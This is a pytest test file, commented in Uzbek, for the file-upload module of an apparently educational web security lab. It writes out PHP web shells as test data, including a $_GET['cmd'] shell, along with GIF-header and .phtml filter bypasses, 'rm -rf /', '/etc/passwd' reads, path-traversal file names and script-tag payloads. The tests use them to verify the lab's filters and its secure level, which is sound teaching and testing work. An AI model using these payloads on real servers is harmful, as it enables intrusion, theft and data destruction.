"""Fayl yuklash moduli testlari."""
import io
import re
import time
from html import unescape
from pathlib import Path

import pytest

import core
from conftest import FLAG_RE
from modules import upload

URL = "/modul/upload/"
DARAJALAR = core.SOLVABLE_LEVELS
PHP = b'<?php readfile("/flag.txt"); ?>'
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 20
# daraja: (nom, Content-Type, tarkib)
HUJUM = {
    "oson": ("shell.php", "application/x-php", PHP),
    "orta": ("shell.php", "image/png", PHP),
    "qiyin": ("shell.phtml", "image/gif", b"GIF89a" + PHP),
}


def yubor(talaba, nom, tur, tarkib):
    return talaba.client.post(URL, data={"fayl": (io.BytesIO(tarkib), nom, tur)})


def sahifa(resp):
    return unescape(resp.get_data(as_text=True))


def havola(html):
    """Sahifadagi "Faylni ochish" havolasi."""
    m = re.search(r'href="(/modul/upload/fayl/[^"]+)"', html)
    return m and m.group(1)


def xato(html):
    m = re.search(r'alert-danger">([^<]*)', html)
    return m and m.group(1)


def hujum(talaba, level, payload=None, args=""):
    """Yuklaydi va sahifadagi havola orqali ochadi."""
    talaba.daraja(level)
    h = havola(sahifa(yubor(talaba, *(payload or HUJUM[level]))))
    return sahifa(talaba.client.get(h + args)) if h else ""


def sandbox():
    return Path(core.DATA_DIR) / "lab_upload"


# ------------------------------------------------------------------ Hujumlar

@pytest.mark.parametrize("level", DARAJALAR)
def test_hujum_flagni_chiqaradi(ali, level):
    assert FLAG_RE.findall(hujum(ali, level)) == [ali.flag(level, "upload")]


@pytest.mark.parametrize("level", list(core.LEVELS))
def test_oddiy_rasm_yuklanadi_va_korinadi(ali, level):
    html = hujum(ali, level, ("rasm.png", "image/png", PNG))
    assert not FLAG_RE.search(html) and xato(html) is None and 'class="avatar"' in html
    resp = ali.client.get(URL + "rasm")
    assert resp.data == PNG and resp.mimetype == "image/png"


@pytest.mark.parametrize("level, payload", [
    ("orta", HUJUM["oson"]),
    ("qiyin", HUJUM["oson"]),
    ("qiyin", HUJUM["orta"]),
    ("qiyin", ("shell.php", "image/gif", b"GIF89a" + PHP)),
    ("qiyin", ("shell.PhP", "image/gif", b"GIF89a" + PHP)),
    ("qiyin", ("shell.phtml", "image/gif", PHP)),
])
def test_filtrlar_oson_hujumni_toxtatadi(ali, level, payload):
    ali.daraja(level)
    html = sahifa(yubor(ali, *payload))
    assert xato(html) and havola(html) is None


@pytest.mark.parametrize("nom", ["shell.txt", "shell.php.png", "shell.png", "php"])
def test_php_bolmagan_kengaytma_bajarilmaydi(ali, nom):
    html = hujum(ali, "oson", (nom, "image/png", PHP))
    assert "Faylni ochish" in html and not FLAG_RE.search(html)


@pytest.mark.parametrize("kod, args", [
    (b"<?php system('cat /flag.txt'); ?>", ""),
    (b"<?= shell_exec(\"cat /flag.txt\") ?>", ""),
    (b"<?php echo file_get_contents('/flag.txt');", ""),
    (b"<?PHP system($_GET['cmd']); ?>", "?cmd=cat+/flag.txt"),
])
def test_boshqa_web_shelllar(ali, kod, args):
    assert FLAG_RE.search(hujum(ali, "oson", ("s.php", "text/plain", kod), args))


@pytest.mark.parametrize("kod", [
    b"readfile('/flag.txt')", b"<?php readfile('/etc/passwd'); ?>", b"<?php system('rm -rf /'); ?>",
    b"<?php system('cat /flag.txt; id'); ?>", b"<?php readfile('../../platform.db'); ?>",
    b"<?php readfile('secret.key'); ?>", b"<?php phpinfo(); ?>", b"",
])
def test_simulyatsiya_flag_bermaydigan_holatlar(ali, kod):
    html = hujum(ali, "oson", ("s.php", "text/plain", kod))
    assert "Server javobi" in html
    assert not FLAG_RE.search(html) and ali.app.config["SECRET_KEY"] not in html and "root:" not in html


# ------------------------------------------------------------ Xavfsiz daraja

@pytest.mark.parametrize("level", DARAJALAR)
def test_xavfsiz_darajada_hujum_ishlamaydi(ali, level):
    assert not FLAG_RE.search(hujum(ali, "xavfsiz", HUJUM[level]))
    assert ali.client.get(URL + "fayl/" + HUJUM[level][0]).status_code == 404


@pytest.mark.parametrize("nom", [f"s{e}" for e in sorted(upload.PHP_KENGAYTMALAR)]
                         + ["s.PHTML", "s.gif.php", "s.svg", "s.html", "s", "s.php.", "s.php "])
def test_xavfsiz_oq_royxat(ali, nom):
    ali.daraja("xavfsiz")
    html = sahifa(yubor(ali, nom, "image/gif", b"GIF89a" + PHP))
    assert xato(html) and havola(html) is None


def test_xavfsiz_tarkib_kengaytmaga_mos_bolishi_kerak(ali):
    ali.daraja("xavfsiz")
    assert xato(sahifa(yubor(ali, "a.png", "image/png", b"GIF89a")))
    assert xato(sahifa(yubor(ali, "a.gif", "image/gif", PHP)))


def test_xavfsiz_php_kodli_gif_bajarilmaydi_va_nomi_tasodifiy(ali):
    html = hujum(ali, "xavfsiz", ("meniki.gif", "image/gif", b"GIF89a" + PHP))
    assert "meniki" not in html and not FLAG_RE.search(html)
    assert re.search(r"fayl/[0-9a-f]{32}\.gif", html)


def test_xavfsiz_saqlangan_php_ham_bajarilmaydi(ali):
    # Tekshiruv aylanib o'tilgan taqdirda ham papka bajarilmaydigan
    upload.saqla(ali.id, "xavfsiz", "s.php", PHP)
    ali.daraja("xavfsiz")
    assert not FLAG_RE.search(sahifa(ali.client.get(URL + "fayl/s.php")))


# -------------------------------------------------------------- Izolyatsiya

@pytest.mark.parametrize("nom", ["../../platform.db", "../secret.key", "..\\..\\secret.key", "/etc/passwd",
                                 "a/../../../x.php", "oddiy.php"])
def test_fayl_faqat_sandboxga_yoziladi(ali, nom):
    ali.daraja("oson")
    oldin = {p: p.read_bytes() for p in Path(core.DATA_DIR).glob("*") if p.is_file()}
    yubor(ali, nom, "text/plain", b"HUJUM")
    assert {p: p.read_bytes() for p in Path(core.DATA_DIR).glob("*") if p.is_file()} == oldin
    assert [p.name for p in sandbox().iterdir()] == [f"{ali.id}_oson.bin"]


@pytest.mark.parametrize("nom", ["..", ".", "...", "a/..", "x" * 200 + ".php", "a\x00.php", "<script>.php", "a\n.php"])
def test_notogri_nom_rad_etiladi(nom):
    with pytest.raises(ValueError):
        upload.toza_nom(nom)


@pytest.mark.parametrize("yol", ["../secret.key", "..%2f..%2fplatform.db", "%2e%2e/secret.key", "boshqa.php"])
def test_fayl_manzili_orqali_boshqa_fayl_oqilmaydi(ali, yol):
    hujum(ali, "oson")
    resp = ali.client.get(URL + "fayl/" + yol)
    assert resp.status_code == 404
    assert ali.app.config["SECRET_KEY"] not in resp.get_data(as_text=True)


@pytest.mark.parametrize("nom", ["x.html", "x.svg", "x.php", "x.txt"])
def test_yuklangan_html_platformada_bajarilmaydi(ali, nom):
    ali.daraja("oson")
    h = havola(sahifa(yubor(ali, nom, "text/html", b"<script>alert(1)</script>")))
    assert "<script>alert" not in ali.client.get(h).get_data(as_text=True)
    assert ali.client.get(URL + "rasm").status_code == 404


def test_rasm_xavfsiz_headerlar_bilan_qaytadi(ali):
    hujum(ali, "oson", ("x.html", "text/html", b"GIF89a<script>alert(1)</script>"))
    resp = ali.client.get(URL + "rasm")
    assert resp.mimetype == "image/gif"
    assert resp.headers["X-Content-Type-Options"] == "nosniff"
    assert "sandbox" in resp.headers["Content-Security-Policy"]


def test_katta_fayl_rad_etiladi(ali):
    ali.daraja("oson")
    for hajm in (upload.MAX_HAJM + 1, upload.MAX_HAJM * 20):
        assert yubor(ali, "a.png", "image/png", b"a" * hajm).status_code == 413
    assert not sandbox().exists()
    assert yubor(ali, "a.png", "image/png", b"a" * upload.MAX_HAJM).status_code == 200


def test_hajmi_nomalum_sorov_rad_etiladi(ali):
    resp = ali.client.post(URL, input_stream=io.BytesIO(b"x" * 100), content_type="multipart/form-data; boundary=b",
                           headers={"Transfer-Encoding": "chunked"})
    assert resp.status_code == 413


def test_har_talabaga_har_darajada_bitta_fayl(ali, vali):
    for i in range(3):
        hujum(ali, "oson", (f"f{i}.php", "text/plain", PHP))
    assert len(list(sandbox().iterdir())) == 1
    vali.daraja("oson")
    assert havola(sahifa(vali.client.get(URL))) is None
    assert vali.client.get(URL + "fayl/f2.php").status_code == 404


def test_fayl_ochiriladi(ali):
    hujum(ali, "oson")
    ali.client.post(URL, data={"amal": "ochir"})
    assert list(sandbox().iterdir()) == []
    assert ali.client.post(URL, data={"amal": "ochir"}).status_code == 200


def test_faylsiz_sorov(ali):
    assert xato(sahifa(ali.client.post(URL, data={"a": "b"}))) == "Fayl tanlanmagan."


@pytest.mark.parametrize("boshi, takror", [("", "<?php "), ("<?php system(", " "), ("<?php ", "system("),
                                           ("", "<?="), ("<?php system($_GET[", "a")])
def test_simulyatsiya_katta_kirishda_tez(boshi, takror):
    matn = (boshi + takror * upload.MAX_HAJM)[:upload.MAX_HAJM]
    bosh = time.perf_counter()
    upload.php_simulyatsiya(matn, {}, "F")
    assert time.perf_counter() - bosh < 2


def test_platform_db_ga_yozmaydi(ali):
    for level in DARAJALAR:
        ali.daraja(level)
    oldin = Path(core.DB_PATH).read_bytes()
    for level in DARAJALAR:
        hujum(ali, level)
    assert Path(core.DB_PATH).read_bytes() == oldin


# --------------------------------------------------------- Flag topshirish

@pytest.mark.parametrize("level", DARAJALAR)
def test_olingan_flag_solves_jadvaliga_yoziladi(ali, level):
    assert "To'g'ri!" in ali.topshir(FLAG_RE.search(hujum(ali, level)).group(), "upload")
    with ali.app.app_context():
        rows = core.get_db().execute("SELECT user_id, module, level FROM solves").fetchall()
    assert [tuple(r) for r in rows] == [(ali.id, "upload", level)]


@pytest.mark.parametrize("level", DARAJALAR)
def test_boshqa_talabaning_flagi_qabul_qilinmaydi(ali, vali, level):
    flag = FLAG_RE.search(hujum(ali, level)).group()
    assert "Flag noto'g'ri" in vali.topshir(flag, "upload")
    assert vali.yechilgan("upload") == ali.yechilgan("upload") == set()


# ------------------------------------------------------------------- Sahifa

@pytest.mark.parametrize("level", list(core.LEVELS))
def test_sahifada_nazariya_maslahat_va_manba_kod_bor(ali, level):
    ali.daraja(level)
    html = ali.client.get(URL).get_data(as_text=True)
    assert "A04: Insecure Design" in html
    assert 3 <= html.count("-maslahatni ochish") <= 4
    assert f"def daraja_{level}(fayl):" in html


@pytest.mark.parametrize("yol", ["", "rasm", "fayl/a.php"])
def test_kirmagan_foydalanuvchi_login_sahifasiga_yonaltiriladi(app, yol):
    resp = app.test_client().get(URL + yol)
    assert resp.status_code == 302 and resp.headers["Location"].endswith("/kirish")
